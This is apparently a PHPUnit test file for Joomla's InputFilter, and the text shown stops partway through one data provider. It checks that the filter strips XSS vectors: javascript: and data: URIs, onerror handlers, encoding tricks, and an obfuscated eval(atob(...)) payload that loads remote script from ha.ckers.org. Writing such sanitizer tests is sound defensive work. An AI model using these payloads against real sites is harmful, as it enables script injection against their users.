<?php

/**
 * @copyright  Copyright (C) 2005 - 2021 Open Source Matters, Inc. All rights reserved.
 * @license    GNU General Public License version 2 or later; see LICENSE
 */

namespace Joomla\Filter\Tests;

use Joomla\Filter\InputFilter;
use Joomla\Filter\Tests\Stubs\ArbitraryObject;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

/**
 * Test class for Filter\InputFilter
 *
 * @note   Do not refactor providers to use Generators, they rely on being able to overwrite keys from the generic cases
 * @since  1.0
 */
class InputFilterTest extends TestCase
{
    /**
     * Number of repetitions of the payload snippet for the small sample of the complexity tests.
     */
    private const BASE_REPETITIONS = 20000;

    /**
     * The factor the input is grown by for the second sample.
     */
    private const GROWTH_FACTOR = 4;

    /**
     * The maximum runtime factor allowed when the input grows by GROWTH_FACTOR.
     *
     * Linear behaviour means a factor of about 4, quadratic behaviour a factor of about 16.
     */
    private const MAX_RUNTIME_FACTOR = 8.0;

    /**
     * Produces the array of test cases common to all test runs.
     *
     * @return  array  Two dimensional array of test cases. Each row consists of three values
     *                 The first is the type of input data, the second is the actual input data,
     *                 the third is the expected result of filtering, and the fourth is
     *                 the failure message identifying the source of the data.
     */
    public static function casesGeneric(): array
    {
        $input = '!"#$%&\'()*+,-./0123456789:;<=>?@ABCDEFGHIJKLMNOPQRSTUVWXYZ[\\]^_`' .
            'abcdefghijklmnopqrstuvwxyz{|}~â‚¬â€šÆ’â€žâ€¦â€ â€¡Ë†â€°Å â€¹Å’Å½â€˜â€™â€œâ' .
            '€�â€¢â€“â€”Ëœâ„¢Å¡â€ºÅ“Å¾Å¸Â¡Â¢Â£Â¤Â¥Â' .
            '¦Â§Â¨Â©ÂªÂ«Â¬Â­Â®Â¯Â°Â±Â²Â³Â´ÂµÂ¶Â·' .
            'Â¸Â¹ÂºÂ»Â¼Â½Â¾Â¿Ã€Ã�Ã‚ÃƒÃ„Ã…Ã†Ã‡ÃˆÃ‰ÃŠÃ‹' .
            'ÃŒÃ�ÃŽÃ�Ã�Ã‘Ã’Ã“Ã”Ã•Ã–Ã—Ã˜Ã™ÃšÃ›ÃœÃ�ÃžÃ' .
            'ŸÃ Ã¡Ã¢Ã£Ã¤Ã¥Ã¦Ã§Ã¨Ã©ÃªÃ«Ã¬Ã­Ã®Ã¯Ã' .
            '°Ã±Ã²Ã³Ã´ÃµÃ¶Ã·Ã¸Ã¹ÃºÃ»Ã¼Ã½Ã¾Ã¿';

        return [
            'int_01' => [
                'int',
                $input,
                123456789,
                'From generic cases',
            ],
            'integer' => [
                'integer',
                $input,
                123456789,
                'From generic cases',
            ],
            'int_02' => [
                'int',
                'abc123456789abc123456789',
                123456789,
                'From generic cases',
            ],
            'int_03' => [
                'int',
                '123456789abc123456789abc',
                123456789,
                'From generic cases',
            ],
            'int_04' => [
                'int',
                'empty',
                0,
                'From generic cases',
            ],
            'int_05' => [
                'int',
                'ab-123ab',
                -123,
                'From generic cases',
            ],
            'int_06' => [
                'int',
                '-ab123ab',
                123,
                'From generic cases',
            ],
            'int_07' => [
                'int',
                '-ab123.456ab',
                123,
                'From generic cases',
            ],
            'int_08' => [
                'int',
                '456',
                456,
                'From generic cases',
            ],
            'int_09' => [
                'int',
                '-789',
                -789,
                'From generic cases',
            ],
            'int_10' => [
                'int',
                -789,
                -789,
                'From generic cases',
            ],
            'int_11' => [
                'int',
                '',
                0,
                'From generic cases',
            ],
            'int_12' => [
                'int',
                [1, 3, 9],
                [1, 3, 9],
                'From generic cases',
            ],
            'int_13' => [
                'int',
                [1, 'ab-123ab', '-ab123.456ab'],
                [1, -123, 123],
                'From generic cases',
            ],
            'uint_1' => [
                'uint',
                -789,
                789,
                'From generic cases',
            ],
            'uint_2' => [
                'uint',
                '',
                0,
                'From generic cases',
            ],
            'uint_3' => [
                'uint',
                [-1, -3, -9],
                [1, 3, 9],
                'From generic cases',
            ],
            'uint_4' => [
                'uint',
                [1, 'ab-123ab', '-ab123.456ab'],
                [1, 123, 123],
                'From generic cases',
            ],
            'float_01' => [
                'float',
                $input,
                123456789.0,
                'From generic cases',
            ],
            'double' => [
                'double',
                $input,
                123456789.0,
                'From generic cases',
            ],
            'float_02' => [
                'float',
                20.20,
                20.2,
                'From generic cases',
            ],
            'float_03' => [
                'float',
                '-38.123',
                -38.123,
                'From generic cases',
            ],
            'float_04' => [
                'float',
                'abc-12.456',
                -12.456,
                'From generic cases',
            ],
            'float_05' => [
                'float',
                '-abc12.456',
                12.456,
                'From generic cases',
            ],
            'float_06' => [
                'float',
                'abc-12.456abc',
                -12.456,
                'From generic cases',
            ],
            'float_07' => [
                'float',
                'abc-12 . 456',
                -12.0,
                'From generic cases',
            ],
            'float_08' => [
                'float',
                'abc-12. 456',
                -12.0,
                'From generic cases',
            ],
            'float_09' => [
                'float',
                '',
                0.0,
                'From generic cases',
            ],
            'float_10' => [
                'float',
                '27.3e-34',
                27.3e-34,
                'From generic cases',
            ],
            'float_11' => [
                'float',
                [1.0, 3.1, 6.2],
                [1.0, 3.1, 6.2],
                'From generic cases',
            ],
            'float_13' => [
                'float',
                [1.0, 'abc-12. 456', 'abc-12.456abc'],
                [1.0, -12.0, -12.456],
                'From generic cases',
            ],
            'float_14' => [
                'float',
                [1.0, 'abcdef-7E-10', '+27.3E-34', '+27.3e-34'],
                [1.0, -7E-10, 27.3E-34, 27.3e-34],
                'From generic cases',
            ],
            'bool_0' => [
                'bool',
                $input,
                true,
                'From generic cases',
            ],
            'boolean' => [
                'boolean',
                $input,
                true,
                'From generic cases',
            ],
            'bool_1' => [
                'bool',
                true,
                true,
                'From generic cases',
            ],
            'bool_2' => [
                'bool',
                false,
                false,
                'From generic cases',
            ],
            'bool_3' => [
                'bool',
                '',
                false,
                'From generic cases',
            ],
            'bool_4' => [
                'bool',
                0,
                false,
                'From generic cases',
            ],
            'bool_5' => [
                'bool',
                1,
                true,
                'From generic cases',
            ],
            'bool_6' => [
                'bool',
                null,
                false,
                'From generic cases',
            ],
            'bool_7' => [
                'bool',
                'false',
                true,
                'From generic cases',
            ],
            'bool_8' => [
                'bool',
                ['false', null, true, false, 1, 0, ''],
                [true, false, true, false, true, false, false],
                'From generic cases',
            ],
            'word_01' => [
                'word',
                $input,
                'ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz',
                'From generic cases',
            ],
            'word_02' => [
                'word',
                null,
                '',
                'From generic cases',
            ],
            'word_03' => [
                'word',
                123456789,
                '',
                'From generic cases',
            ],
            'word_04' => [
                'word',
                'word123456789',
                'word',
                'From generic cases',
            ],
            'word_05' => [
                'word',
                '123456789word',
                'word',
                'From generic cases',
            ],
            'word_06' => [
                'word',
                'w123o4567r89d',
                'word',
                'From generic cases',
            ],
            'word_07' => [
                'word',
                ['w123o', '4567r89d'],
                ['wo', 'rd'],
                'From generic cases',
            ],
            'alnum_01' => [
                'alnum',
                $input,
                '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
                'From generic cases',
            ],
            'alnum_02' => [
                'alnum',
                null,
                '',
                'From generic cases',
            ],
            'alnum_03' => [
                'alnum',
                '~!@#$%^&*()_+abc',
                'abc',
                'From generic cases',
            ],
            'alnum_04' => [
                'alnum',
                ['~!@#$%^abc', '&*()_+def'],
                ['abc', 'def'],
                'From generic cases',
            ],
            'cmd_string' => [
                'cmd',
                $input,
                '-.0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz',
                'From generic cases',
            ],
            'cmd_array' => [
                'cmd',
                [$input, $input],
                [
                    '-.0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz',
                    '-.0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz',
                ],
                'From generic cases',
            ],
            'base64_string' => [
                'base64',
                $input,
                '+/0123456789=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
                'From generic cases',
            ],
            'base64_array' => [
                'base64',
                [$input, $input],
                [
                    '+/0123456789=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
                    '+/0123456789=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
                ],
                'From generic cases',
            ],
            'array' => [
                'array',
                [1, 3, 6],
                [1, 3, 6],
                'From generic cases',
            ],
            'relative path' => [
                'path',
                'images/system',
                'images/system',
                'From generic cases',
            ],
            'path with double separator' => [
                'path',
                'images//system',
                'images/system',
                'From generic cases',
            ],
            'url as path' => [
                'path',
                'http://www.fred.com/josephus',
                '',
                'From generic cases',
            ],
            'empty path' => [
                'path',
                '',
                '',
                'From generic cases',
            ],
            'absolute path' => [
                'path',
                '/images/system',
                '/images/system',
                'From generic cases',
            ],
            'path array' => [
                'path',
                ['images/system', '/var/www/html/index.html'],
                ['images/system', '/var/www/html/index.html'],
                'From generic cases',
            ],
            'long path' => [
                'path',
                '/var/www/html/pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf',
                '/var/www/html/pub/diplom_labors/2016/2016_Elfimova_O_rpz.pdf',
                'From generic cases',
            ],
            'windows path' => [
                'path',
                'C:\Documents\Newsletters\Summer2018.pdf',
                'C:\Documents\Newsletters\Summer2018.pdf',
                'From generic cases',
            ],
            'windows path lowercase drive letter' => [
                'path',
                'c:\Documents\Newsletters\Summer2018.pdf',
                'c:\Documents\Newsletters\Summer2018.pdf',
                'From generic cases',
            ],
            'windows path folder' => [
                'path',
                'C:\Documents\Newsletters',
                'C:\Documents\Newsletters',
                'From generic cases',
            ],
            'windows path with lower case drive letter' => [
                'path',
                'c:\Documents\Newsletters',
                'c:\Documents\Newsletters',
                'From generic cases',
            ],
            'windows path with two drive letters' => [
                'path',
                'CC:\Documents\Newsletters',
                '',
                'From generic cases',
            ],
            'windows path without drive letter' => [
                'path',
                'Documents\Newsletters',
                'Documents\Newsletters',
                'From generic cases',
            ],
            'windows path with double separator' => [
                'path',
                'C:\Documents\Newsletters\\Summer2018.pdf',
                'C:\Documents\Newsletters\Summer2018.pdf',
                'From generic cases',
            ],
            'windows path with 2 times double separator' => [
                'path',
                'C:\Documents\\Newsletters\\Summer2018.pdf',
                'C:\Documents\Newsletters\Summer2018.pdf',
                'From generic cases',
            ],
            'windows path with 3 times double separator' => [
                'path',
                'C:\\Documents\\Newsletters\\Summer2018.pdf',
                'C:\Documents\Newsletters\Summer2018.pdf',
                'From generic cases',
            ],
            'windows path with /' => [
                'path',
                'C:\\Documents\\Newsletters/tmp',
                'C:\Documents\Newsletters\tmp',
                'From generic cases',
            ],
            'windows path with 2 times /' => [
                'path',
                'C:\\Documents/Newsletters/tmp',
                'C:\Documents\Newsletters\tmp',
                'From generic cases',
            ],
            'windows path with 3 times /' => [
                'path',
                'C:/Documents/Newsletters/tmp',
                'C:\Documents\Newsletters\tmp',
                'From generic cases',
            ],
            'user_01' => [
                'username',
                '&<f>r%e\'d',
                'fred',
                'From generic cases',
            ],
            'user_02' => [
                'username',
                'fred',
                'fred',
                'From generic cases',
            ],
            'user_03' => [
                'username',
                ['&<f>r%e\'d', '$user69'],
                ['fred', '$user69'],
                'From generic cases',
            ],
            'user_04' => [
                'username',
                'фамилия',
                'фамилия',
                'From generic cases',
            ],
            'user_05' => [
                'username',
                'Φρεντ',
                'Φρεντ',
                'From generic cases',
            ],
            'user_06' => [
                'username',
                'محمد',
                'محمد',
                'From generic utf-8 multibyte cases',
            ],
            'trim_01' => [
                'trim',
                'nonbreaking nonbreaking',
                'nonbreaking nonbreaking',
                'From generic cases',
            ],
            'trim_02' => [
                'trim',
                'multi　multi',
                'multi　multi',
                'From generic cases',
            ],
            'trim_03' => [
                'trim',
                ['nonbreaking nonbreaking', 'multi　multi'],
                ['nonbreaking nonbreaking', 'multi　multi'],
                'From generic cases',
            ],
            'trim_04' => [
                'trim',
                ['Saccà', 'Saccà'],
                ['Saccà', 'Saccà'],
                'CMS issue 6803'
            ],
            'string_01' => [
                'string',
                '123.567',
                '123.567',
                'From generic cases',
            ],
            'string_single_quote' => [
                'string',
                "this is a 'test' of ?",
                "this is a 'test' of ?",
                'From generic cases',
            ],
            'string_double_quote' => [
                'string',
                'this is a "test" of "double" quotes',
                'this is a "test" of "double" quotes',
                'From generic cases',
            ],
            'string_odd_double_quote' => [
                'string',
                'this is a "test of "odd number" of quotes',
                'this is a "test of "odd number" of quotes',
                'From generic cases',
            ],
            'string_odd_mixed_quote' => [
                'string',
                'this is a "test\' of "odd number" of quotes',
                'this is a "test\' of "odd number" of quotes',
                'From generic cases',
            ],
            'string_array' => [
                'string',
                ['this is a "test\' of "odd number" of quotes', 'executed in an array'],
                ['this is a "test\' of "odd number" of quotes', 'executed in an array'],
                'From generic cases',
            ],
            'HTML script tag' => [
                'raw',
                '<script type="text/javascript">alert("foo");</script>',
                '<script type="text/javascript">alert("foo");</script>',
                'From generic cases',
            ],
            'nested HTML tags' => [
                'raw',
                '<p>This is a test of a html <b>snippet</b></p>',
                '<p>This is a test of a html <b>snippet</b></p>',
                'From generic cases',
            ],
            'numeric string' => [
                'raw',
                '0123456789',
                '0123456789',
                'From generic cases',
            ],
            'issue#38' => [
                'raw',
                1,
                1,
                'From generic cases',
            ],
            'unknown_01' => [
                '',
                '123.567',
                '123.567',
                'From generic cases',
            ],
            'unknown_02' => [
                '',
                [1, 3, 9],
                ['1', '3', '9'],
                'From generic cases',
            ],
            'unknown_03' => [
                '',
                ["key" => "Value", "key2" => "This&amp;That"],
                ["key" => "Value", "key2" => "This&That"],
                'From generic cases',
            ],
            'unknown_04' => [
                '',
                12.6,
                '12.6',
                'From generic cases',
            ],
            'tag_01' => [
                '',
                '<em',
                'em',
                'From generic cases',
            ],
            'Kill script' => [
                '',
                '<img src="javascript:alert();" />',
                '<img />',
                'From generic cases',
            ],
            'Kill html data uris' => [
                '',
                '<a href="data:text/html,<script>alert(1)</script>">Data link</a>',
                '<a>Data link</a>',
                'From generic cases',
            ],
            'Kill script with tab' => [
                '',
                "<img src=\"java\tscript:alert();\" />",
                '<img />',
                'From generic cases',
            ],
            'Kill script with encoded tab' => [
                '',
                "<img src=\"java&#x09;script:alert();\" />",
                '<img />',
                'From generic cases',
            ],
            'Kill script with space' => [
                '',
                '<img src="java script:alert();" />',
                '<img />',
                'From generic cases',
            ],
            'Kill script with newline entity' => [
                '',
                '<img src="java&NewLine;script:alert();" />',
                '<img />',
                'From generic cases',
            ],
            'Kill script with numeric line feed &#10;' => [
                'string',
                '<a href="java&#10;script:alert(1)">click</a>',
                'click',
                'From XSS bypass issues - numeric LF',
            ],
            'Kill script with hex line feed &#xA;' => [
                'string',
                '<a href="java&#xA;script:alert(1)">click</a>',
                'click',
                'From XSS bypass issues - hex LF',
            ],
            'Kill script with NewLine entity' => [
                'string',
                '<a href="java&NewLine;script:alert(1)">click</a>',
                'click',
                'From XSS bypass issues - &NewLine;',
            ],
            'Nested tags' => [
                '',
                '<em><strong>Fred</strong></em>',
                '<em><strong>Fred</strong></em>',
                'From generic cases',
            ],
            'Nested tags 02' => [
                '',
                '<em><strong>Φρεντ</strong></em>',
                '<em><strong>Φρεντ</strong></em>',
                'From generic cases',
            ],
            'Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strong>محمد</strong></em>',
                '<em><strong>محمد</strong></em>',
                'From generic utf-8 multibyte cases',
            ],
            'Malformed Nested tags' => [
                '',
                '<em><strongFred</strong></em>',
                '<em>strongFred</strong></em>',
                'From generic cases',
            ],
            'Malformed Nested tags inversed' => [
                '',
                '</scr>class=;pagebreak" title=" title"<strongFred<figure />',
                '</scr>class=;pagebreak" title=" title"strongFred<figure />',
                'From generic cases',
            ],
            'Malformed Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strongمحمد</strong></em>',
                '<em>strongمحمد</strong></em>',
                'From generic utf-8 multibyte cases',
            ],
            'Unquoted Attribute Without Space' => [
                '',
                '<img height=300>',
                '<img height="300" />',
                'From generic cases',
            ],
            'Unquoted Attribute' => [
                '',
                '<img height=300 />',
                '<img height="300" />',
                'From generic cases',
            ],
            'Single quoted Attribute' => [
                '',
                '<img height=\'300\' />',
                '<img height="300" />',
                'From generic cases',
            ],
            'Attribute is zero' => [
                '',
                '<img height=0 />',
                '<img height="0" />',
                'From generic cases',
            ],
            'Attribute value missing' => [
                '',
                '<img height= />',
                '<img height="" />',
                'From generic cases',
            ],
            'Attribute without =' => [
                '',
                '<img height="300" ismap />',
                '<img height="300" />',
                'From generic cases',
            ],
            'Attribute with newline' => [
                '',
                "<span title=\"foo\nbar\"></span>",
                "<span title=\"foobar\"></span>",
                'From generic cases',
            ],
            'Attribute with tab in html data uri' => [
                '',
                "<a href=\"data:text/\thtml;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">Data link</a>",
                "<a>Data link</a>",
                'From generic cases',
            ],
            'Bad Attribute Name' => [
                '',
                '<br 3bb />',
                '<br />',
                'From generic cases',
            ],
            'Bad Tag Name' => [
                '',
                '<300 />',
                '',
                'From generic cases',
            ],
            'tracker9725' => [
                'string',
                '<img class="one two" />',
                '<img class="one two" />',
                'Test for recursion with single tags - From generic cases',
            ],
            'missing_quote' => [
                'string',
                '<img height="123 />',
                'img height="123 /&gt;"',
                'From generic cases',
            ],
        ];
    }

    /**
     * Produces the array of test cases for plain allowed test run.
     *
     * @return  array  Two dimensional array of test cases. Each row consists of three values
     *                 The first is the type of input data, the second is the actual input data,
     *                 the third is the expected result of filtering, and the fourth is
     *                 the failure message identifying the source of the data.
     */
    public static function allowed(): array
    {
        $casesSpecific = [
            'Kill script' => [
                '',
                '<img src="javascript:alert();" />',
                '',
                'From specific cases',
            ],
            'Kill html data uris' => [
                '',
                '<a href="data:text/html,<script>alert(1)</script>">Data link</a>',
                'Data link',
                'From specific cases',
            ],
            'Kill script with tab' => [
                '',
                "<img src=\"java\tscript:alert();\" />",
                '',
                'From specific cases',
            ],
            'Kill script with encoded tab' => [
                '',
                "<img src=\"java&#x09;script:alert();\" />",
                '',
                'From specific cases',
            ],
            'Kill script with space' => [
                '',
                '<img src="java script:alert();" />',
                '',
                'From specific cases',
            ],
            'Kill script with newline entity' => [
                '',
                '<img src="java&NewLine;script:alert();" />',
                '',
                'From specific cases',
            ],
            'Nested tags' => [
                '',
                '<em><strong>Fred</strong></em>',
                'Fred',
                'From specific cases',
            ],
            'Nested tags 02' => [
                '',
                '<em><strong>Φρεντ</strong></em>',
                'Φρεντ',
                'From specific cases',
            ],
            'Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strong>محمد</strong></em>',
                'محمد',
                'From specific utf-8 multibyte cases',
            ],
            'Malformed Nested tags' => [
                '',
                '<em><strongFred</strong></em>',
                'strongFred',
                'From specific cases',
            ],

            'Malformed Nested tags inversed' => [
                '',
                '</scr>class=;pagebreak" title=" title"<strongFred<figure />',
                'class=;pagebreak" title=" title"strongFred',
                'From generic cases',
            ],
            'Malformed Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strongمحمد</strong></em>',
                'strongمحمد',
                'From specific utf-8 multibyte cases',
            ],
            'Malformed Tag with RIGHT DOUBLE QUOTATION MARK' => [
                '',
                'style="background:url()’”><img src=x onerror=alert(1) x=<a href="test">test</a>',
                'style="background:url()’”>img src=x onerror=alert(1) x=test',
                'From specific utf-8 multibyte cases',
            ],
            'UTF8offset' => [
                '',
                "\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\"><img src=x onerror=alert(1)>",
                "\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\">",
                'From specific utf-8 multibyte cases',
            ],
            'Unquoted Attribute Without Space' => [
                '',
                '<img height=300>',
                '',
                'From specific cases',
            ],
            'Unquoted Attribute' => [
                '',
                '<img height=300 />',
                '',
                'From specific cases',
            ],
            'Single quoted Attribute' => [
                '',
                '<img height=\'300\' />',
                '',
                'From specific cases',
            ],
            'Attribute is zero' => [
                '',
                '<img height=0 />',
                '',
                'From specific cases',
            ],
            'Attribute value missing' => [
                '',
                '<img height= />',
                '',
                'From specific cases',
            ],
            'Attribute without =' => [
                '',
                '<img height="300" ismap />',
                '',
                'From specific cases',
            ],
            'Attribute with newline' => [
                '',
                "<span title=\"foo\nbar\">Foo</span>",
                "Foo",
                'From specific cases',
            ],
            'Attribute with tab in html data uri' => [
                '',
                "<a href=\"data:text/\thtml;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">Data link</a>",
                "Data link",
                'From generic cases',
            ],
            'Bad Attribute Name' => [
                '',
                '<br 300 />',
                '',
                'From specific cases',
            ],
            'tracker9725' => [
                // Test for recursion with single tags
                'string',
                '<img class="one two" />',
                '',
                'From specific cases',
            ],
            'tracker24258' => [
                // Test for recursion on attributes
                'string',
                '<scrip &nbsp; t>alert(\'test\');</scrip t>',
                'alert(\'test\');',
                'From generic cases',
            ],
            'Attribute with dash' => [
                'string',
                '<img data-value="1" />',
                '',
                'From generic cases',
            ],
        ];

        return array_merge(self::casesGeneric(), $casesSpecific);
    }

    /**
     * Execute a test case on clean() called as member with default filter settings (allowed - no html).
     *
     * @param   string  $type       The type of input
     * @param   string  $data       The input
     * @param   string  $expected   The expected result for this test.
     * @param   string  $caseGroup  The failure message identifying source of test case.
     *
     * @return  void
     */
    #[DataProvider('allowed')]
    public function testCleanByCallingMember($type, $data, $expected, $caseGroup)
    {
        $this->assertSame($expected, (new InputFilter())->clean($data, $type));
    }

    /**
     * Produces the array of test cases for the allowed img tag test run.
     *
     * @return  array  Two dimensional array of test cases. Each row consists of three values
     *                 The first is the type of input data, the second is the actual input data,
     *                 the third is the expected result of filtering, and the fourth is
     *                 the failure message identifying the source of the data.
     */
    public static function allowImg(): array
    {
        $security20110329bString = "<img src='<img src='/onerror=eval" .
            "(atob(/KGZ1bmN0aW9uKCl7dHJ5e3ZhciBkPWRvY3VtZW50LGI9ZC5ib2R5LHM9ZC5jcmVhdGVFbGVtZW50KCdzY3JpcHQnKTtzLnNldEF0dHJpYnV0ZSgnc3J" .
            "jJywnaHR0cDovL2hhLmNrZXJzLm9yZy94c3MuanMnKTtiLmFwcGVuZENoaWxkKHMpO31jYXRjaChlKXt9fSkoKTs=/.source))//'/> ";

        $casesSpecific = [
            'Kill script' => [
                '',
                '<img src="javascript:alert();" />',
                '<img />',
                'From specific cases',
            ],
            'Kill html data uris' => [
                '',
                '<a href="data:text/html,<script>alert(1)</script>">Data link</a>',
                'Data link',
                'From specific cases',
            ],
            'Kill script with tab' => [
                '',
                "<img src=\"java\tscript:alert();\" />",
                '<img />',
                'From generic cases',
            ],
            'Kill script with encoded tab' => [
                '',
                "<img src=\"java&#x09;script:alert();\" />",
                '<img />',
                'From generic cases',
            ],
            'Kill script with space' => [
                '',
                '<img src="java script:alert();" />',
                '<img />',
                'From generic cases',
            ],
            'Kill script with newline entity' => [
                '',
                '<img src="java&NewLine;script:alert();" />',
                '<img />',
                'From generic cases',
            ],
            'Nested tags' => [
                '',
                '<em><strong>Fred</strong></em>',
                'Fred',
                'From specific cases',
            ],
            'Nested tags 02' => [
                '',
                '<em><strong>Φρεντ</strong></em>',
                'Φρεντ',
                'From specific cases',
            ],
            'Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strong>محمد</strong></em>',
                'محمد',
                'From specific utf-8 multibyte cases',
            ],
            'Malformed Nested tags' => [
                '',
                '<em><strongFred</strong></em>',
                'strongFred',
                'From specific cases',
            ],

            'Malformed Nested tags inversed' => [
                '',
                '</scr>class=;pagebreak" title=" title"<strongFred<figure />',
                'class=;pagebreak" title=" title"strongFred',
                'From generic cases',
            ],
            'Malformed Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strongمحمد</strong></em>',
                'strongمحمد',
                'From specific utf-8 multibyte cases',
            ],
            'Malformed Tag with RIGHT DOUBLE QUOTATION MARK' => [
                '',
                'style="background:url()’”><img src=x onerror=alert(1) x=<a href="test">test</a>',
                'style="background:url()’”>img src=x onerror=alert(1) x=test',
                'From specific utf-8 multibyte cases',
            ],
            'UTF8offset' => [
                '',
                "\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\"><img src=x onerror=alert(1)>",
                "\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\xf0\"><img />",
                'From specific utf-8 multibyte cases',
            ],
            'Unquoted Attribute Without Space' => [
                '',
                '<img height=300>',
                '<img />',
                'From specific cases',
            ],
            'Unquoted Attribute' => [
                '',
                '<img height=300 />',
                '<img />',
                'From specific cases',
            ],
            'Single quoted Attribute' => [
                '',
                '<img height=\'300\' />',
                '<img />',
                'From specific cases',
            ],
            'Attribute is zero' => [
                '',
                '<img height=0 />',
                '<img />',
                'From specific cases',
            ],
            'Attribute value missing' => [
                '',
                '<img height= />',
                '<img />',
                'From specific cases',
            ],
            'Attribute without =' => [
                '',
                '<img height="300" ismap />',
                '<img />',
                'From specific cases',
            ],
            'Attribute with newline' => [
                '',
                "<span title=\"foo\nbar\">Foo</span>",
                "Foo",
                'From specific cases',
            ],
            'Attribute with tab in html data uri' => [
                '',
                "<a href=\"data:text/\thtml;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">Data link</a>",
                "Data link",
                'From generic cases',
            ],
            'Bad Attribute Name' => [
                '',
                '<br 300 />',
                '',
                'From specific cases',
            ],
            'tracker9725' => [
                // Test for recursion with single tags
                'string',
                '<img class="one two" />',
                '<img />',
                'From specific cases',
            ],
            'security_20110329a' => [
                'string',
                "<img src='<img src='///'/> ",
                '<img /> ',
                'From specific cases',
            ],
            'security_20110329b' => [
                'string',
                $security20110329bString,
                '<img /> ',
                'From specific cases',
            ],
            'hanging_quote' => [
                'string',
                "<img src=\' />",
                '<img />',
                'From specific cases',
            ],
            'hanging_quote2' => [
                'string',
                '<img src slkdjls " this is "more " stuff',
                'img src slkdjls " this is "more " stuff',
                'From specific cases',
            ],
            'hanging_quote3' => [
                'string',
                "<img src=\"\'\" />",
                '<img />',
                'From specific cases',
            ],
            'Attribute with dash' => [
                'string',
                '<img data-value="1" />',
                '<img />',
                'From generic cases',
            ],
        ];

        return array_merge(self::casesGeneric(), $casesSpecific);
    }

    /**
     * Execute a test case on clean() called as member with custom filter settings.
     *
     * @param   string  $type     The type of input
     * @param   string  $data     The input
     * @param   string  $expect   The expected result for this test.
     * @param   string  $message  The failure message identifying the source of the test case.
     *
     * @return  void
     */
    #[DataProvider('allowImg')]
    public function testCleanWithImgAllowed($type, $data, $expect, $message)
    {
        $this->assertEquals(
            $expect,
            (new InputFilter(['img'], [], 0, 0))->clean($data, $type),
            $message
        );
    }

    /**
     * Produces the array of test cases for the allowed class attribute test run.
     *
     * @return  array  Two dimensional array of test cases. Each row consists of three values
     *                 The first is the type of input data, the second is the actual input data,
     *                 the third is the expected result of filtering, and the fourth is
     *                 the failure message identifying the source of the data.
     */
    public static function allowClass(): array
    {
        $casesSpecific = [
            'Kill script' => [
                '',
                '<img src="javascript:alert();" />',
                '',
                'From specific cases',
            ],
            'Kill html data uris' => [
                '',
                '<a href="data:text/html,<script>alert(1)</script>">Data link</a>',
                'Data link',
                'From specific cases',
            ],
            'Kill script with tab' => [
                '',
                "<img src=\"java\tscript:alert();\" />",
                '',
                'From specific cases',
            ],
            'Kill script with encoded tab' => [
                '',
                "<img src=\"java&#x09;script:alert();\" />",
                '',
                'From specific cases',
            ],
            'Kill script with space' => [
                '',
                '<img src="java script:alert();" />',
                '',
                'From specific cases',
            ],
            'Kill script with newline entity' => [
                '',
                '<img src="java&NewLine;script:alert();" />',
                '',
                'From specific cases',
            ],
            'Nested tags' => [
                '',
                '<em><strong>Fred</strong></em>',
                'Fred',
                'From specific cases',
            ],
            'Nested tags 02' => [
                '',
                '<em><strong>Φρεντ</strong></em>',
                'Φρεντ',
                'From specific cases',
            ],
            'Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strong>محمد</strong></em>',
                'محمد',
                'From specific utf-8 multibyte cases',
            ],
            'Malformed Nested tags' => [
                '',
                '<em><strongFred</strong></em>',
                'strongFred',
                'From specific cases',
            ],
            'Malformed Nested tags inversed' => [
                '',
                '</scr>class=;pagebreak" title=" title"<strongFred<figure />',
                'class=;pagebreak" title=" title"strongFred',
                'From generic cases',
            ],
            'Malformed Nested tags with utf-8 multibyte persian characters' => [
                '',
                '<em><strongمحمد</strong></em>',
                'strongمحمد',
                'From specific utf-8 multibyte cases',
            ],
            'Unquoted Attribute Without Space' => [
                '',
                '<img height=300>',
                '',
                'From specific cases',
            ],
            'Unquoted Attribute' => [
                '',
                '<img height=300 />',
                '',
                'From specific cases',
            ],
            'Single quoted Attribute' => [
                '',
                '<img height=\'300\' />',
                '',
                'From specific cases',
            ],
            'Attribute is zero' => [
                '',
                '<img height=0 />',
                '',
                'From specific cases',
            ],
            'Attribute value missing' => [
                '',
                '<img height= />',
                '',
                'From specific cases',
            ],
            'Attribute without =' => [
                '',
                '<img height="300" ismap />',
                '',
                'From specific cases',
            ],
            'Attribute with newline' => [
                '',
                "<span title=\"foo\nbar\">Foo</span>",
                "Foo",
                'From specific cases',
            ],
            'Attribute with tab in html data uri' => [
                '',
                "<a href=\"data:text/\thtml;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">Data link</a>",
                "Data link",
                'From generic cases',
            ],
            'Bad Attribute Name' => [
                '',
                '<br 300 />',
                '',
                'From specific cases',
            ],
            'tracker9725' => [
                // Test for recursion with single tags
                'string',
                '<img class="one two" />',
                '',
                'From specific cases',
            ],
            'Attribute with dash' => [
                'string',
                '<img data-value="1" />',
                '',
